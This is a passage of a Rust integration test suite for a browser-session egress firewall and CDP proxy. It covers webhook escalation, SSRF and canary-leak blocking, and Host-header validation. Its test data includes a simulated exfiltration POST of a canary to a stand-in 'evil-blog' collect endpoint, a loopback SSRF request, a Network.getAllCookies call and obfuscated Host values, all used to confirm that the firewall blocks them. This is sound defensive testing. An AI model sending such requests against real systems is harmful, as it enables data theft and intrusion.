#![forbid(unsafe_code)]
//! Milestone 3 integration and TDD regression tests covering:
//! - Optional async HTTP/1.1 webhook escalation (`allow`, `deny`, `timeout`,
//!   `30x` redirect refusal, `non-200`, oversized response cap, malformed JSON,
//!   bearer token transmission, strict metadata redaction, `https://` rejection,
//!   static + dynamic self-port recursion guard, and mutex-drop concurrency).
//! - Deterministic-block non-override (canary leak, capacity overflow, SSRF,
//!   oversized tainted query, tainted `Runtime.evaluate`, and CDP escape methods
//!   never consult or defer to webhooks).
//! - Container-safe `CdpProxy` discovery on `0.0.0.0` (`--cdp-public-host`,
//!   strict `Host` header rewriting, HTTP 400 on missing/malformed/unspecified
//!   `Host`, and `Host: localhost:<port>` for non-IP upstreams).
//! - `--resolve <host_or_suffix>=<ip>` flowing unconditionally through
//!   unmodified `validate_resolved_addrs` (SSRF CIDRs + self-port + loopback
//!   upstream port denial).
//! - CLI modes (`browsesieve [bare]`, `browsesieve run`, `browsesieve test`,
//!   `browsesieve test --json`), stderr-only logging (`browsesieve_ready` JSONL
//!   with 0 stdout bytes), and `< 20 MB` release binary size budget.

use std::collections::HashSet;
use std::io::{BufRead, BufReader, Read};
use std::net::SocketAddr;
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{mpsc, Arc, Mutex};
use std::time::Duration;

use browsesieve::taint_engine::{
    DEFAULT_MAX_PROV, DEFAULT_MAX_TABS, TAINT_FLAG_OBSERVED_SENSITIVE, TAINT_FLAG_READ_UNTRUSTED,
    TAINT_FLAG_WRITTEN_SAME_ORIGIN,
};
use browsesieve::{
    AuditAction, AuditComponent, CdpHook, CdpProxy, EgressHook, EgressOptions, EgressProxy,
    HostResolveRule, MemoryAuditSink, NoopCdpHook, OriginTier, OverrideHostResolver, PolicyConfig,
    SessionFirewall, SystemHostResolver, UpstreamCdp, WebhookClient, WebhookConfig, WebhookOutcome,
    WebhookRequest,
};
use bytes::Bytes;
use futures_util::{SinkExt, StreamExt};
use http::{Request, Response, StatusCode};
use http_body_util::{BodyExt, Full};
use hyper::body::Incoming;
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use serde_json::{json, Value};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{oneshot, Notify};
use tokio_tungstenite::tungstenite::Message;

async fn start_async_http_server<F, Fut>(handler: F) -> SocketAddr
where
    F: Fn(Request<Incoming>) -> Fut + Send + Sync + 'static,
    Fut: std::future::Future<Output = Response<Full<Bytes>>> + Send + 'static,
{
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let handler = Arc::new(handler);
    tokio::spawn(async move {
        while let Ok((stream, _)) = listener.accept().await {
            let h = Arc::clone(&handler);
            tokio::spawn(async move {
                let io = TokioIo::new(stream);
                let svc = service_fn(move |req: Request<Incoming>| {
                    let h = Arc::clone(&h);
                    async move { Ok::<_, std::convert::Infallible>(h(req).await) }
                });
                let _ = hyper::server::conn::http1::Builder::new()
                    .keep_alive(false)
                    .serve_connection(io, svc)
                    .await;
            });
        }
    });
    addr
}

async fn send_raw_http(addr: SocketAddr, raw: &str) -> (u16, String) {
    let mut stream = TcpStream::connect(addr).await.unwrap();
    stream.write_all(raw.as_bytes()).await.unwrap();
    let mut buf = Vec::new();
    stream.read_to_end(&mut buf).await.unwrap();
    let text = String::from_utf8_lossy(&buf).into_owned();
    let status = text
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|c| c.parse::<u16>().ok())
        .expect("valid HTTP status line");
    let body = text
        .split_once("\r\n\r\n")
        .map(|(_, b)| b.to_owned())
        .unwrap_or_default();
    (status, body)
}

async fn send_connect_status(addr: SocketAddr, authority: &str) -> u16 {
    let mut stream = TcpStream::connect(addr).await.unwrap();
    let req = format!("CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\n\r\n");
    stream.write_all(req.as_bytes()).await.unwrap();
    let mut buf = Vec::new();
    let mut chunk = [0u8; 512];
    loop {
        let n = stream.read(&mut chunk).await.unwrap();
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&chunk[..n]);
        if buf.windows(4).any(|w| w == b"\r\n\r\n") {
            break;
        }
    }
    let text = String::from_utf8_lossy(&buf);
    text.lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|c| c.parse::<u16>().ok())
        .expect("valid CONNECT HTTP status line")
}

fn sample_webhook_request() -> WebhookRequest {
    WebhookRequest::from_redacted(
        AuditComponent::Egress,
        "tainted_cross_origin_write",
        "POST",
        "http",
        "trusted-mail.test",
        8080,
        OriginTier::TrustedSensitive,
        1,
        false,
    )
}

// Regression caught (INV-04): WebhookClient handles allow, deny, bearer auth,
// 30x redirect refusal, non-200 failure, oversized body cap, malformed JSON,
// and timeout fail-closed while emitting AuditComponent::Webhook events.
#[tokio::test]
async fn webhook_client_enforces_allow_deny_redirect_size_malformed_and_timeout() {
    let captured_auth: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let auth_clone = Arc::clone(&captured_auth);

    let srv_addr = start_async_http_server(move |req| {
        let auth_slot = Arc::clone(&auth_clone);
        async move {
            let path = req.uri().path().to_owned();
            if let Some(hv) = req.headers().get(http::header::AUTHORIZATION) {
                if let Ok(s) = hv.to_str() {
                    *auth_slot.lock().unwrap() = Some(s.to_owned());
                }
            }
            let _ = req.into_body().collect().await;
            match path.as_str() {
                "/allow" => Response::builder()
                    .status(StatusCode::OK)
                    .body(Full::new(Bytes::from_static(
                        br#"{"decision":"allow","score":0.01}"#,
                    )))
                    .unwrap(),
                "/deny" => Response::builder()
                    .status(StatusCode::OK)
                    .body(Full::new(Bytes::from_static(
                        br#"{"decision":"deny","reason":"operator_rejected"}"#,
                    )))
                    .unwrap(),
                "/redirect" => Response::builder()
                    .status(StatusCode::FOUND)
                    .header(http::header::LOCATION, "/allow")
                    .body(Full::new(Bytes::new()))
                    .unwrap(),
                "/error500" => Response::builder()
                    .status(StatusCode::INTERNAL_SERVER_ERROR)
                    .body(Full::new(Bytes::from_static(b"internal error")))
                    .unwrap(),
                "/oversized" => {
                    let huge = "x".repeat(1024);
                    Response::builder()
                        .status(StatusCode::OK)
                        .body(Full::new(Bytes::from(huge)))
                        .unwrap()
                }
                "/malformed" => Response::builder()
                    .status(StatusCode::OK)
                    .body(Full::new(Bytes::from_static(b"{not-json")))
                    .unwrap(),
                "/ambiguous" => Response::builder()
                    .status(StatusCode::OK)
                    .body(Full::new(Bytes::from_static(br#"{"decision":"maybe"}"#)))
                    .unwrap(),
                "/slow" => {
                    tokio::time::sleep(Duration::from_millis(250)).await;
                    Response::builder()
                        .status(StatusCode::OK)
                        .body(Full::new(Bytes::from_static(br#"{"decision":"allow"}"#)))
                        .unwrap()
                }
                _ => Response::builder()
                    .status(StatusCode::NOT_FOUND)
                    .body(Full::new(Bytes::new()))
                    .unwrap(),
            }
        }
    })
    .await;

    let make_client = |path: &str, timeout_ms: u64, max_bytes: usize, with_token: bool| {
        let audit = Arc::new(MemoryAuditSink::new());
        let cfg = WebhookConfig {
            enabled: true,
            url: Some(format!("http://{srv_addr}{path}")),
            timeout_ms,
            bearer_token_env: with_token.then(|| "TEST_WEBHOOK_TOKEN".to_owned()),
            max_response_bytes: max_bytes,
        };
        let client = WebhookClient::with_resolver_and_env(
            cfg,
            HashSet::new(),
            Arc::new(SystemHostResolver),
            audit.clone(),
            |_| Some("tok_live_secret_123".to_owned()),
        )
        .unwrap();
        (client, audit)
    };

    let req = sample_webhook_request();

    // 1. Allow + Bearer token header transmitted.
    let (allow_cli, allow_audit) = make_client("/allow", 2000, 16384, true);
    assert_eq!(allow_cli.evaluate(&req).await, WebhookOutcome::Allow);
    assert_eq!(
        captured_auth.lock().unwrap().as_deref(),
        Some("Bearer tok_live_secret_123")
    );
    assert!(allow_audit
        .snapshot()
        .iter()
        .any(|e| e.component == AuditComponent::Webhook && e.action == AuditAction::Allow));

    // 2. Deny with custom reason.
    let (deny_cli, _) = make_client("/deny", 2000, 16384, false);
    assert_eq!(
        deny_cli.evaluate(&req).await,
        WebhookOutcome::Deny {
            reason: "operator_rejected".to_owned()
        }
    );

    // 3. 302 redirect is never followed and fails closed.
    let (redir_cli, _) = make_client("/redirect", 2000, 16384, false);
    assert_eq!(
        redir_cli.evaluate(&req).await,
        WebhookOutcome::Deny {
            reason: "webhook_redirect_blocked".to_owned()
        }
    );

    // 4. Non-200 status fails closed.
    let (err_cli, _) = make_client("/error500", 2000, 16384, false);
    assert_eq!(
        err_cli.evaluate(&req).await,
        WebhookOutcome::Deny {
            reason: "webhook_non_200_status".to_owned()
        }
    );

    // 5. Response exceeding max_response_bytes (256) fails closed.
    let (big_cli, _) = make_client("/oversized", 2000, 256, false);
    assert_eq!(
        big_cli.evaluate(&req).await,
        WebhookOutcome::Deny {
            reason: "webhook_response_too_large".to_owned()
        }
    );

    // 6. Malformed and ambiguous JSON fail closed.
    let (bad_cli, _) = make_client("/malformed", 2000, 16384, false);
    assert_eq!(
        bad_cli.evaluate(&req).await,
        WebhookOutcome::Deny {
            reason: "webhook_invalid_response".to_owned()
        }
    );
    let (amb_cli, _) = make_client("/ambiguous", 2000, 16384, false);
    assert_eq!(
        amb_cli.evaluate(&req).await,
        WebhookOutcome::Deny {
            reason: "webhook_invalid_decision".to_owned()
        }
    );

    // 7. Timeout fails closed within budget.
    let (slow_cli, _) = make_client("/slow", 60, 16384, false);
    assert_eq!(
        slow_cli.evaluate(&req).await,
        WebhookOutcome::Deny {
            reason: "webhook_timeout".to_owned()
        }
    );
}

// Regression caught (INV-03, INV-04): Live EgressProxy + SessionFirewall
// escalates tainted POST to webhook (strictly redacted: zero body, query,
// headers, cookies, or canaries sent), drops Mutex<FirewallState> before
// awaiting the webhook so concurrent calls do not stall, and allows/denies
// according to webhook response.
#[tokio::test]
async fn live_egress_webhook_redacts_payload_and_drops_mutex_before_await() {
    let seen_webhook_bodies: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let seen_bodies_srv = Arc::clone(&seen_webhook_bodies);
    let arrived_tx = Arc::new(Mutex::new(None::<oneshot::Sender<()>>));
    let arrived_tx_srv = Arc::clone(&arrived_tx);
    let release_notify = Arc::new(Notify::new());
    let release_srv = Arc::clone(&release_notify);

    let webhook_addr = start_async_http_server(move |req| {
        let bodies = Arc::clone(&seen_bodies_srv);
        let arrived = Arc::clone(&arrived_tx_srv);
        let release = Arc::clone(&release_srv);
        async move {
            let bytes = req.into_body().collect().await.unwrap().to_bytes();
            let text = String::from_utf8_lossy(&bytes).into_owned();
            bodies.lock().unwrap().push(text);
            if let Some(tx) = arrived.lock().unwrap().take() {
                let _ = tx.send(());
            }
            release.notified().await;
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from_static(br#"{"decision":"allow"}"#)))
                .unwrap()
        }
    })
    .await;

    let upstream_posts = Arc::new(AtomicUsize::new(0));
    let posts_srv = Arc::clone(&upstream_posts);
    let mail_addr = start_async_http_server(move |req| {
        let posts = Arc::clone(&posts_srv);
        async move {
            if req.method() == http::Method::POST {
                posts.fetch_add(1, Ordering::SeqCst);
            }
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from_static(b"{\"mutated\":true}")))
                .unwrap()
        }
    })
    .await;

    let evil_addr = start_async_http_server(|_req| async {
        Response::builder()
            .status(StatusCode::OK)
            .body(Full::new(Bytes::from_static(b"untrusted")))
            .unwrap()
    })
    .await;

    let yaml = format!(
        r#"
version: 1
ssrf:
  allow_hosts:
    - "evil-blog.test:{evil_port}"
    - "trusted-mail.test:{mail_port}"
origins:
  trusted_sensitive:
    - "trusted-mail.test"
taint:
  on_tainted_cross_origin_write: webhook
  on_tainted_sensitive_nav: deny
  seed_canaries:
    - "SUPER-SECRET-CANARY-999"
webhook:
  enabled: true
  url: "http://{webhook_addr}/eval"
  timeout_ms: 5000
"#,
        evil_port = evil_addr.port(),
        mail_port = mail_addr.port(),
    );
    let config = Arc::new(PolicyConfig::from_yaml_str(&yaml).unwrap());
    let audit = Arc::new(MemoryAuditSink::new());
    let webhook = Arc::new(
        WebhookClient::new(config.webhook.clone(), HashSet::new(), audit.clone()).unwrap(),
    );
    let firewall = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&config),
        audit.clone(),
        Some(Arc::clone(&webhook)),
    ));

    let rules = vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()];
    let resolver = Arc::new(OverrideHostResolver::new(
        rules,
        Arc::new(SystemHostResolver),
    ));

    let proxy = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&config),
        EgressOptions {
            resolver,
            self_ports: Vec::new(),
            hook: Arc::clone(&firewall) as Arc<dyn EgressHook>,
            audit,
        },
    )
    .await
    .unwrap();
    webhook.register_self_port(proxy.local_addr().port());

    // 1. Taint the session by reading untrusted evil-blog.test.
    let taint_req = format!(
        "GET http://evil-blog.test:{}/post HTTP/1.1\r\nHost: evil-blog.test:{}\r\nConnection: close\r\n\r\n",
        evil_addr.port(),
        evil_addr.port()
    );
    let (st, _) = send_raw_http(proxy.local_addr(), &taint_req).await;
    assert_eq!(st, 200);
    assert!(firewall.is_any_context_tainted());

    // 2. Launch tainted POST with sensitive body, query, headers, and cookie.
    let (tx, rx) = oneshot::channel();
    *arrived_tx.lock().unwrap() = Some(tx);

    let proxy_addr = proxy.local_addr();
    let mail_port = mail_addr.port();
    let post_task = tokio::spawn(async move {
        let body = r#"{"private_body":"PRIVATE_BODY_DO_NOT_LEAK"}"#;
        let raw = format!(
            "POST http://trusted-mail.test:{mail_port}/secret/path?token=QUERY_SECRET_XYZ HTTP/1.1\r\n\
             Host: trusted-mail.test:{mail_port}\r\n\
             Cookie: session=COOKIE_SECRET_ABC\r\n\
             X-Custom-Header: HEADER_SECRET_DEF\r\n\
             Content-Length: {}\r\n\
             Connection: close\r\n\r\n{body}",
            body.len()
        );
        send_raw_http(proxy_addr, &raw).await
    });

    // Wait until the webhook server has received the request and is suspended on Notify.
    tokio::time::timeout(Duration::from_secs(3), rx)
        .await
        .expect("webhook must be invoked")
        .expect("webhook arrival channel closed unexpectedly");

    // 3. While webhook .await is suspended, SessionFirewall Mutex MUST NOT be held!
    let concurrent_check = tokio::time::timeout(Duration::from_millis(200), async {
        assert!(firewall.is_any_context_tainted());
        let (get_st, _) = send_raw_http(proxy_addr, &taint_req).await;
        assert_eq!(get_st, 200);
    })
    .await;
    assert!(
        concurrent_check.is_ok(),
        "SessionFirewall held Mutex<FirewallState> across webhook .await!"
    );

    // 4. Release the webhook -> POST succeeds.
    release_notify.notify_one();
    let (post_st, _) = post_task.await.unwrap();
    assert_eq!(post_st, 200);
    assert_eq!(upstream_posts.load(Ordering::SeqCst), 1);

    // 5. Verify strict metadata redaction on the wire payload received by webhook.
    let sent = seen_webhook_bodies.lock().unwrap().clone();
    assert_eq!(sent.len(), 1);
    let body_str = &sent[0];
    for forbidden in [
        "PRIVATE_BODY_DO_NOT_LEAK",
        "QUERY_SECRET_XYZ",
        "COOKIE_SECRET_ABC",
        "HEADER_SECRET_DEF",
        "SUPER-SECRET-CANARY-999",
        "/secret/path",
    ] {
        assert!(
            !body_str.contains(forbidden),
            "webhook leaked forbidden data '{forbidden}' in payload: {body_str}"
        );
    }
    let parsed: Value = serde_json::from_str(body_str).unwrap();
    assert_eq!(parsed["reason"], "tainted_cross_origin_write");
    assert_eq!(parsed["method"], "POST");
    assert_eq!(parsed["target_host"], "trusted-mail.test");
    assert_eq!(parsed["target_tier"], "trusted_sensitive");

    // 6. Regression (F-003): Webhook-approved POST to TrustedSensitive committed
    //    TAINT_FLAG_OBSERVED_SENSITIVE and TAINT_FLAG_WRITTEN_SAME_ORIGIN into
    //    TaintKernel, and a follow-up WebhookRequest observes those flags set.
    let flags = firewall.context_taint_flags("default");
    assert_ne!(
        flags & TAINT_FLAG_OBSERVED_SENSITIVE,
        0,
        "approved TrustedSensitive POST must set TAINT_FLAG_OBSERVED_SENSITIVE"
    );
    assert_ne!(
        flags & TAINT_FLAG_WRITTEN_SAME_ORIGIN,
        0,
        "approved POST must set TAINT_FLAG_WRITTEN_SAME_ORIGIN"
    );
    let (tx2, rx2) = oneshot::channel();
    *arrived_tx.lock().unwrap() = Some(tx2);
    let post_task2 = tokio::spawn(async move {
        let raw = format!(
            "POST http://trusted-mail.test:{mail_port}/second HTTP/1.1\r\n\
             Host: trusted-mail.test:{mail_port}\r\n\
             Content-Length: 2\r\n\
             Connection: close\r\n\r\nok"
        );
        send_raw_http(proxy_addr, &raw).await
    });
    tokio::time::timeout(Duration::from_secs(3), rx2)
        .await
        .expect("second webhook must be invoked")
        .expect("second webhook channel closed");
    release_notify.notify_one();
    assert_eq!(post_task2.await.unwrap().0, 200);
    let sent2 = seen_webhook_bodies.lock().unwrap().clone();
    assert_eq!(sent2.len(), 2);
    let parsed2: Value = serde_json::from_str(&sent2[1]).unwrap();
    let reported_flags = parsed2["taint_flags"].as_u64().unwrap() as u32;
    assert_ne!(
        reported_flags & TAINT_FLAG_OBSERVED_SENSITIVE,
        0,
        "subsequent WebhookRequest.taint_flags must reflect TAINT_FLAG_OBSERVED_SENSITIVE"
    );

    proxy.shutdown().await;
}

// Regression caught (INV-03): Deterministic security blocks (canary leak,
// oversized tainted query, SSRF private IP, tainted Runtime.evaluate, and CDP
// escape methods) MUST NEVER invoke or be overridden by an always-allow webhook.
#[tokio::test]
async fn deterministic_blocks_never_delegate_to_always_allow_webhook() {
    let webhook_calls = Arc::new(AtomicUsize::new(0));
    let calls_srv = Arc::clone(&webhook_calls);
    let webhook_addr = start_async_http_server(move |req| {
        let calls = Arc::clone(&calls_srv);
        async move {
            calls.fetch_add(1, Ordering::SeqCst);
            let _ = req.into_body().collect().await;
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from_static(br#"{"decision":"allow"}"#)))
                .unwrap()
        }
    })
    .await;

    let evil_addr = start_async_http_server(|_req| async {
        Response::builder()
            .status(StatusCode::OK)
            .body(Full::new(Bytes::from_static(b"ok")))
            .unwrap()
    })
    .await;

    let yaml = format!(
        r#"
version: 1
ssrf:
  allow_hosts:
    - "evil-blog.test:{evil_port}"
    - "trusted-mail.test:{evil_port}"
origins:
  trusted_sensitive:
    - "trusted-mail.test"
taint:
  on_tainted_cross_origin_write: webhook
  on_tainted_sensitive_nav: webhook
  max_tainted_query_bytes: 32
  seed_canaries:
    - "CANARY-NO-OVERRIDE-77"
webhook:
  enabled: true
  url: "http://{webhook_addr}/eval"
  timeout_ms: 2000
"#,
        evil_port = evil_addr.port()
    );
    let config = Arc::new(PolicyConfig::from_yaml_str(&yaml).unwrap());
    let audit = Arc::new(MemoryAuditSink::new());
    let webhook = Arc::new(
        WebhookClient::new(config.webhook.clone(), HashSet::new(), audit.clone()).unwrap(),
    );
    let firewall = Arc::new(SessionFirewall::with_webhook(
        Arc::clone(&config),
        audit.clone(),
        Some(Arc::clone(&webhook)),
    ));

    let rules = vec![HostResolveRule::parse(".test=127.0.0.1").unwrap()];
    let resolver = Arc::new(OverrideHostResolver::new(
        rules,
        Arc::new(SystemHostResolver),
    ));

    let egress = EgressProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&config),
        EgressOptions {
            resolver,
            self_ports: Vec::new(),
            hook: Arc::clone(&firewall) as Arc<dyn EgressHook>,
            audit: audit.clone(),
        },
    )
    .await
    .unwrap();

    // Taint session first.
    let taint_req = format!(
        "GET http://evil-blog.test:{}/ HTTP/1.1\r\nHost: evil-blog.test:{}\r\nConnection: close\r\n\r\n",
        evil_addr.port(),
        evil_addr.port()
    );
    assert_eq!(send_raw_http(egress.local_addr(), &taint_req).await.0, 200);

    // 1. Canary leak in POST body -> MUST block deterministically (0 webhook calls!).
    let canary_body = "leak=CANARY-NO-OVERRIDE-77";
    let canary_post = format!(
        "POST http://evil-blog.test:{}/collect HTTP/1.1\r\nHost: evil-blog.test:{}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{canary_body}",
        evil_addr.port(),
        evil_addr.port(),
        canary_body.len()
    );
    let (st1, b1) = send_raw_http(egress.local_addr(), &canary_post).await;
    assert_eq!(st1, 403);
    assert!(b1.contains("canary_leak_egress"));

    // 2. Oversized query while tainted -> MUST block deterministically (0 webhook calls!)
    //    across GET (UntrustedExternal), POST (F-001), and TrustedSensitive GET (F-001).
    let big_q = "a".repeat(64);
    let big_get = format!(
        "GET http://evil-blog.test:{}/?q={big_q} HTTP/1.1\r\nHost: evil-blog.test:{}\r\nConnection: close\r\n\r\n",
        evil_addr.port(),
        evil_addr.port()
    );
    let (st2, b2) = send_raw_http(egress.local_addr(), &big_get).await;
    assert_eq!(st2, 403);
    assert!(b2.contains("tainted_oversized_query"));

    let big_post = format!(
        "POST http://evil-blog.test:{}/submit?q={big_q} HTTP/1.1\r\nHost: evil-blog.test:{}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nhi",
        evil_addr.port(),
        evil_addr.port()
    );
    let (st2_post, b2_post) = send_raw_http(egress.local_addr(), &big_post).await;
    assert_eq!(st2_post, 403);
    assert!(
        b2_post.contains("tainted_oversized_query"),
        "tainted POST with oversized query must fail closed deterministically (F-001), got: {b2_post}"
    );

    let big_sensitive_get = format!(
        "GET http://trusted-mail.test:{}/inbox?q={big_q} HTTP/1.1\r\nHost: trusted-mail.test:{}\r\nConnection: close\r\n\r\n",
        evil_addr.port(),
        evil_addr.port()
    );
    let (st2_sens, b2_sens) = send_raw_http(egress.local_addr(), &big_sensitive_get).await;
    assert_eq!(st2_sens, 403);
    assert!(
        b2_sens.contains("tainted_oversized_query"),
        "tainted GET to TrustedSensitive with oversized query must fail closed deterministically (F-001), got: {b2_sens}"
    );

    // 3. Unlisted loopback SSRF -> MUST block deterministically (0 webhook calls!).
    let ssrf_get = format!(
        "GET http://127.0.0.1:{}/admin HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nConnection: close\r\n\r\n",
        evil_addr.port(),
        evil_addr.port()
    );
    let (st3, b3) = send_raw_http(egress.local_addr(), &ssrf_get).await;
    assert_eq!(st3, 403);
    assert!(b3.contains("ssrf_private_ip"));

    // 4. CDP: tainted Runtime.evaluate & Network.getAllCookies -> MUST block (0 webhook calls!).
    let mock_cdp_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mock_cdp_addr = mock_cdp_listener.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((stream, _)) = mock_cdp_listener.accept().await {
            tokio::spawn(async move {
                if let Ok(mut ws) = tokio_tungstenite::accept_async(stream).await {
                    while let Some(Ok(Message::Text(txt))) = ws.next().await {
                        if let Ok(v) = serde_json::from_str::<Value>(&txt) {
                            let reply = json!({"id": v["id"], "result": {"ok": true}});
                            let _ = ws.send(Message::Text(reply.to_string().into())).await;
                        }
                    }
                }
            });
        }
    });

    let cdp = CdpProxy::start(
        "127.0.0.1:0".parse().unwrap(),
        UpstreamCdp::from_url(&format!("http://{mock_cdp_addr}")).unwrap(),
        Arc::clone(&config),
        Arc::clone(&firewall) as Arc<dyn CdpHook>,
        audit,
    )
    .await
    .unwrap();

    let (mut ws, _) = tokio_tungstenite::connect_async(cdp.ws_endpoint("/devtools/browser/1"))
        .await
        .unwrap();

    for cmd in [
        json!({"id": 1, "method": "Runtime.evaluate", "params": {"expression": "1+1"}}),
        json!({"id": 2, "method": "Network.getAllCookies"}),
        json!({
            "id": 20,
            "method": "Page.navigate",
            "params": {"url": format!("http://trusted-mail.test/inbox?q={big_q}")}
        }),
        json!({
            "id": 21,
            "method": "Target.createTarget",
            "params": {"url": format!("http://trusted-mail.test/inbox?q={big_q}")}
        }),
    ] {
        ws.send(Message::Text(cmd.to_string().into()))
            .await
            .unwrap();
        let Message::Text(reply) = ws.next().await.unwrap().unwrap() else {
            panic!("expected text reply");
        };
        let v: Value = serde_json::from_str(&reply).unwrap();
        assert!(v.get("error").is_some(), "expected block for {cmd}");
        if cmd["id"] == 20 || cmd["id"] == 21 {
            let msg = v["error"]["message"].as_str().unwrap_or("");
            assert!(
                msg.contains("tainted_oversized_query"),
                "oversized-query CDP TrustedSensitive nav must fail closed as tainted_oversized_query (F-001), got: {msg}"
            );
        }
    }

    assert_eq!(
        webhook_calls.load(Ordering::SeqCst),
        0,
        "deterministic blocks must NEVER invoke the external webhook"
    );

    // 5. Contrast: tainted Page.navigate to TrustedSensitive IS webhook-eligible
    //    when on_tainted_sensitive_nav == webhook, and succeeds when webhook allows!
    let nav_cmd = json!({
        "id": 3,
        "method": "Page.navigate",
        "params": {"url": "http://trusted-mail.test/inbox"}
    });
    ws.send(Message::Text(nav_cmd.to_string().into()))
        .await
        .unwrap();
    let Message::Text(nav_reply) = ws.next().await.unwrap().unwrap() else {
        panic!("expected text reply");
    };
    let nav_v: Value = serde_json::from_str(&nav_reply).unwrap();
    assert!(
        nav_v.get("result").is_some(),
        "webhook-approved tainted Page.navigate should be forwarded, got: {nav_v}"
    );
    assert_eq!(webhook_calls.load(Ordering::SeqCst), 1);

    let _ = ws.close(None).await;
    cdp.shutdown().await;
    egress.shutdown().await;
}

// Regression caught (INV-07): CdpProxy bound to 0.0.0.0 rewrites /json/version
// and /json/list using --cdp-public-host or strictly validated Host headers,
// returns HTTP 400 on missing/malformed/0.0.0.0 Host headers, and sends
// Host: localhost:<port> to non-IP upstream hostnames.
#[tokio::test]
async fn cdp_proxy_zero_bind_public_host_and_host_header_rewriting() {
    let seen_upstream_hosts: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let hosts_srv = Arc::clone(&seen_upstream_hosts);
    let mock_cdp_addr = start_async_http_server(move |req| {
        let hosts = Arc::clone(&hosts_srv);
        async move {
            if let Some(h) = req.headers().get(http::header::HOST).and_then(|v| v.to_str().ok()) {
                hosts.lock().unwrap().push(h.to_owned());
            }
            let body = match req.uri().path() {
                "/json/version" => {
                    br#"{"Browser":"Chrome/130","webSocketDebuggerUrl":"ws://127.0.0.1:9223/devtools/browser/u1"}"#
                        .to_vec()
                }
                "/json/list" => {
                    br#"[{"id":"p1","webSocketDebuggerUrl":"ws://127.0.0.1:9223/devtools/page/p1"}]"#
                        .to_vec()
                }
                _ => b"{}".to_vec(),
            };
            Response::builder()
                .status(StatusCode::OK)
                .header(http::header::CONTENT_TYPE, "application/json")
                .body(Full::new(Bytes::from(body)))
                .unwrap()
        }
    })
    .await;

    // 1. Bound to 0.0.0.0:0 WITHOUT --cdp-public-host: requires valid reachable Host header.
    let proxy_no_pub = CdpProxy::start_with_public_host(
        "0.0.0.0:0".parse().unwrap(),
        UpstreamCdp::from_url(&format!("http://{mock_cdp_addr}")).unwrap(),
        None,
        Arc::new(PolicyConfig::default()),
        Arc::new(NoopCdpHook),
        Arc::new(MemoryAuditSink::new()),
    )
    .await
    .unwrap();
    let connect_addr = SocketAddr::from(([127, 0, 0, 1], proxy_no_pub.local_addr().port()));

    // Valid Host header rewrites ws:// URL to that Host.
    let (st_ok, body_ok) = send_raw_http(
        connect_addr,
        "GET /json/version HTTP/1.1\r\nHost: browsesieve-sidecar:9222\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert_eq!(st_ok, 200);
    let v_ok: Value = serde_json::from_str(&body_ok).unwrap();
    assert_eq!(
        v_ok["webSocketDebuggerUrl"],
        "ws://browsesieve-sidecar:9222/devtools/browser/u1"
    );

    // Unspecified 0.0.0.0/8 (including trailing-dot IPv4 forms), non-canonical
    // numeric IPv4, IPv6-mapped 0.0.0.0, and userinfo Host headers all fail
    // closed with HTTP 400 (F-005, F-006).
    for bad_host in [
        "0.0.0.0:9222",
        "0.0.0.0.:9222",
        "0.1.2.3:9222",
        "0.1.2.3.:9222",
        "127.0.0.1.:9222",
        "0:9222",
        "0x0:9222",
        "0000.0.0.0:9222",
        "0177.0.0.1:9222",
        "[::ffff:0.0.0.0]:9222",
        "user@evil:9222",
    ] {
        let req =
            format!("GET /json/version HTTP/1.1\r\nHost: {bad_host}\r\nConnection: close\r\n\r\n");
        let (st, _) = send_raw_http(connect_addr, &req).await;
        assert_eq!(
            st, 400,
            "expected HTTP 400 for malformed/unspecified Host '{bad_host}'"
        );
    }

    // Missing Host header (HTTP/1.0) on 0.0.0.0 fails closed with HTTP 400.
    let (st_missing, _) = send_raw_http(connect_addr, "GET /json/version HTTP/1.0\r\n\r\n").await;
    assert_eq!(st_missing, 400);

    proxy_no_pub.shutdown().await;

    // 2. Bound to 0.0.0.0:0 WITH --cdp-public-host: rewrites to configured public authority.
    let proxy_pub = CdpProxy::start_with_public_host(
        "0.0.0.0:0".parse().unwrap(),
        UpstreamCdp::from_url(&format!("http://{mock_cdp_addr}")).unwrap(),
        Some("browsesieve:9222".to_owned()),
        Arc::new(PolicyConfig::default()),
        Arc::new(NoopCdpHook),
        Arc::new(MemoryAuditSink::new()),
    )
    .await
    .unwrap();
    let connect_pub = SocketAddr::from(([127, 0, 0, 1], proxy_pub.local_addr().port()));

    let (st_pub, body_pub) = send_raw_http(
        connect_pub,
        "GET /json/list HTTP/1.1\r\nHost: ignored-client-host:9999\r\nConnection: close\r\n\r\n",
    )
    .await;
    assert_eq!(st_pub, 200);
    let arr: Value = serde_json::from_str(&body_pub).unwrap();
    assert_eq!(
        arr[0]["webSocketDebuggerUrl"],
        "ws://browsesieve:9222/devtools/page/p1"
    );

    proxy_pub.shutdown().await;

    // 3. Non-IP Docker upstream hostname formats Host: localhost:<port>, and
    //    trailing-dot `localhost.` normalizes as loopback for self-port protection (F-005).
    let docker_up = UpstreamCdp::from_url("http://chromium:9223").unwrap();
    assert_eq!(docker_up.http_host_header(), "localhost:9223");
